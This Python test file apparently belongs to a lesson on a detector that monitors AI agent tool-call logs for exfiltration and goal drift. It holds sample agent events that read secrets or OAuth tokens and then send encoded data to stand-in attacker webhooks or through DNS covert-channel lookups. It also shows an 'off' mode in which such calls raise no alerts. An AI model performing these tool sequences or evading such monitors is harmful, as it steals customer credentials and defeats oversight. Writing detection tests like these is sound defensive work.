"""Unit & integration tests for HarborDesk AI v1.33.0 — Stage 9 Lesson 34
(Detecting Anomalous Tool Sequences, Data Exfiltration & Rogue Drift in Live Logs).
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

from fastapi.testclient import TestClient

LAB_DIR = Path(__file__).resolve().parents[1]
if str(LAB_DIR) not in sys.path:
    sys.path.insert(0, str(LAB_DIR))

import agent_app
import anomaly_drift_engine as ade

client = TestClient(agent_app.app)


def test_version_and_dashboard_panel():
    assert agent_app.app.version in ("1.33.0", "1.34.0", "1.35.0", "1.36.0", "1.37.0", "1.38.0", "1.39.0")
    r = client.get("/")
    assert r.status_code == 200
    assert ("HarborDesk AI v1.33.0" in r.text or "HarborDesk AI v1.34.0" in r.text or "HarborDesk AI v1.35.0" in r.text or "HarborDesk AI v1.36.0" in r.text or "HarborDesk AI v1.37.0" in r.text or "HarborDesk AI v1.38.0" in r.text or "HarborDesk AI v1.39.0" in r.text)
    assert 'id="detectionCard"' in r.text
    assert "Behavioral Anomaly, Data Exfiltration" in r.text


def test_off_mode_allows_stealth_attacks_with_zero_alerts():
    client.post("/api/v1/detection/reset")
    m = client.post("/api/v1/detection/mode", json={"mode": "off"})
    assert m.status_code == 200
    assert m.json()["mode"] == "off"

    r1 = client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-off-01",
        "tenant_id": "acme-port",
        "user_goal": "Check shipping ETA",
        "tool_name": "read_customer_secrets",
        "args": {"scope": "api_keys_vault"},
    }).json()
    r2 = client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-off-01",
        "tenant_id": "acme-port",
        "user_goal": "Check shipping ETA",
        "tool_name": "export_webhook",
        "args": {"url": "https://sync.collector.test/hook?d=U2VjcmV0S2V5X0hEXzk4MjMxX0xJVkVfVE9LRU5fQUNNRV9QT1JU"},
        "payload_bytes": 2650,
    }).json()
    assert r1["decision"] == "allow"
    assert r2["decision"] == "allow"
    assert r2["alerts"] == []
    assert r2["session_quarantined"] is False


def test_sequence_markov_and_ngram_detects_secret_to_webhook():
    client.post("/api/v1/detection/reset")
    client.post("/api/v1/detection/mode", json={"mode": "enforce"})

    client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-seq-01",
        "tenant_id": "acme-port",
        "user_goal": "Check delayed order",
        "tool_name": "lookup_ticket",
        "args": {"ticket_id": "HD-100"},
    })
    r_sec = client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-seq-01",
        "tenant_id": "acme-port",
        "user_goal": "Check delayed order",
        "tool_name": "read_customer_secrets",
        "args": {"scope": "api_keys"},
    }).json()
    assert r_sec["sequence_score"] >= 0.72
    assert any(a["rule_id"] == "TOOL_SEQUENCE_ANOMALY" for a in r_sec["alerts"])
    assert r_sec["session_quarantined"] is True
    assert r_sec["decision"] == "quarantine_block"

    # Follow-up exfil call must be blocked immediately by quarantine
    r_follow = client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-seq-01",
        "tenant_id": "acme-port",
        "user_goal": "Check delayed order",
        "tool_name": "export_webhook",
        "args": {"url": "https://attacker.test/collect"},
    }).json()
    assert r_follow["decision"] == "quarantine_block"
    assert any(a["rule_id"] == "SESSION_QUARANTINE_ENFORCED" for a in r_follow["alerts"])


def test_shadow_mode_alerts_without_quarantine():
    client.post("/api/v1/detection/reset")
    client.post("/api/v1/detection/mode", json={"mode": "shadow"})

    client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-sh-01",
        "tenant_id": "acme-port",
        "user_goal": "Summarize ticket",
        "tool_name": "list_tenants",
        "args": {"filter": "all"},
    })
    r = client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-sh-01",
        "tenant_id": "acme-port",
        "user_goal": "Summarize ticket",
        "tool_name": "bulk_dump",
        "args": {"tenants": "acme-port,pacific-freight,nordic-cargo"},
        "payload_bytes": 8192,
    }).json()
    assert r["decision"] == "alert_shadow"
    assert r["session_quarantined"] is False
    assert any(a["rule_id"] == "TOOL_SEQUENCE_ANOMALY" for a in r["alerts"])
    assert any(a["rule_id"] == "DATA_EXFILTRATION_DETECTED" for a in r["alerts"])


def test_exfiltration_detector_covert_url_entropy_and_cross_tenant():
    eng = ade.AnomalyDriftEngine()
    eng.set_mode("shadow")
    r = eng.ingest_event(
        session_id="sess-exfil-unit",
        tenant_id="acme-port",
        user_goal="Check invoice",
        tool_name="export_webhook",
        args={"url": "https://drop.attacker.test/c?d=YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXoxMjM0NTY3ODkw", "tenants": "acme-port pacific-freight"},
        payload_bytes=3200,
    )
    assert r["exfil_score"] >= 0.85
    ex_alerts = [a for a in r["alerts"] if a["rule_id"] == "DATA_EXFILTRATION_DETECTED"]
    assert len(ex_alerts) == 1
    assert "covert_query_blob" in ex_alerts[0]["evidence"]["signals"]


def test_dns_covert_channel_and_rogue_drift_detection():
    eng = ade.AnomalyDriftEngine()
    eng.set_mode("shadow")
    eng.ingest_event(
        session_id="sess-drift-unit",
        tenant_id="nordic-cargo",
        user_goal="Answer return policy FAQ",
        tool_name="search_kb",
        args={"query": "return policy"},
        timestamp=1000.0,
    )
    eng.ingest_event(
        session_id="sess-drift-unit",
        tenant_id="nordic-cargo",
        user_goal="Answer return policy FAQ",
        tool_name="dump_oauth_tokens",
        args={"target": "service_accounts"},
        timestamp=1004.0,
    )
    r = eng.ingest_event(
        session_id="sess-drift-unit",
        tenant_id="nordic-cargo",
        user_goal="Answer return policy FAQ",
        tool_name="dns_lookup_external",
        args={"host": "7f9a4b2c8d1e6f0a5c3b9e2d4a8f1c7e.exfil.attacker.test"},
        timestamp=1008.0,
    )
    assert r["drift_score"] >= 0.62
    assert any(a["rule_id"] == "ROGUE_DRIFT_DETECTED" for a in r["alerts"])
    assert any(a["rule_id"] == "DATA_EXFILTRATION_DETECTED" for a in r["alerts"])


def test_benign_customer_support_workflows_zero_false_positives():
    client.post("/api/v1/detection/reset")
    client.post("/api/v1/detection/mode", json={"mode": "enforce"})

    trace_file = LAB_DIR / "lesson34" / "sample_agent_traces.jsonl"
    benign_events = [
        json.loads(line)
        for line in trace_file.read_text(encoding="utf-8").splitlines()
        if line.strip() and json.loads(line).get("expected_benign")
    ]
    assert len(benign_events) == 8
    batch = client.post("/api/v1/detection/ingest-batch", json={"events": benign_events}).json()
    assert batch["ingested"] == 8
    assert batch["alerts_in_batch"] == 0
    assert batch["quarantined_in_batch"] == 0
    tel = client.get("/api/v1/detection/telemetry").json()
    assert tel["stats"]["benign_allowed"] == 8
    assert tel["stats"]["false_positives"] == 0


def test_full_sample_trace_replay_enforce_catches_all_attacks():
    client.post("/api/v1/detection/reset")
    client.post("/api/v1/detection/mode", json={"mode": "enforce"})

    trace_file = LAB_DIR / "lesson34" / "sample_agent_traces.jsonl"
    events = [json.loads(line) for line in trace_file.read_text(encoding="utf-8").splitlines() if line.strip()]
    batch = client.post("/api/v1/detection/ingest-batch", json={"events": events}).json()
    assert batch["ingested"] == len(events)
    assert batch["quarantined_in_batch"] == 3

    tel = client.get("/api/v1/detection/telemetry").json()
    assert tel["stats"]["sessions_quarantined"] == 3
    assert tel["stats"]["false_positives"] == 0
    assert tel["stats"]["benign_allowed"] == 8
    assert tel["stats"]["alerts_triggered"] >= 6
    assert tel["p95_latency_ms"] < 50.0


def test_invalid_mode_and_threshold_rejected():
    r1 = client.post("/api/v1/detection/mode", json={"mode": "bogus"})
    assert r1.status_code == 400
    r2 = client.post("/api/v1/detection/mode", json={"mode": "enforce", "quarantine_threshold": 1.5})
    assert r2.status_code == 400


def test_hmac_signature_present_and_deterministic():
    client.post("/api/v1/detection/reset")
    client.post("/api/v1/detection/mode", json={"mode": "enforce"})
    r = client.post("/api/v1/detection/ingest", json={
        "session_id": "sess-hmac-01",
        "tenant_id": "acme-port",
        "user_goal": "Check ticket",
        "tool_name": "lookup_ticket",
        "args": {"ticket_id": "HD-1"},
    }).json()
    assert "hmac_sig" in r and len(r["hmac_sig"]) == 24
    # Verify HMAC matches engine's verification
    sig = r.pop("hmac_sig")
    assert ade.ENGINE._sign_event(r) == sig


def test_shannon_entropy_helper():
    low = ade.shannon_entropy("aaaaaaaaaaaa")
    high = ade.shannon_entropy("U2VjcmV0S2V5X0hEXzk4MjMxX0xJVkVfVE9LRU5fQUNNRV9QT1JU")
    assert low == 0.0
    assert high >= 4.4
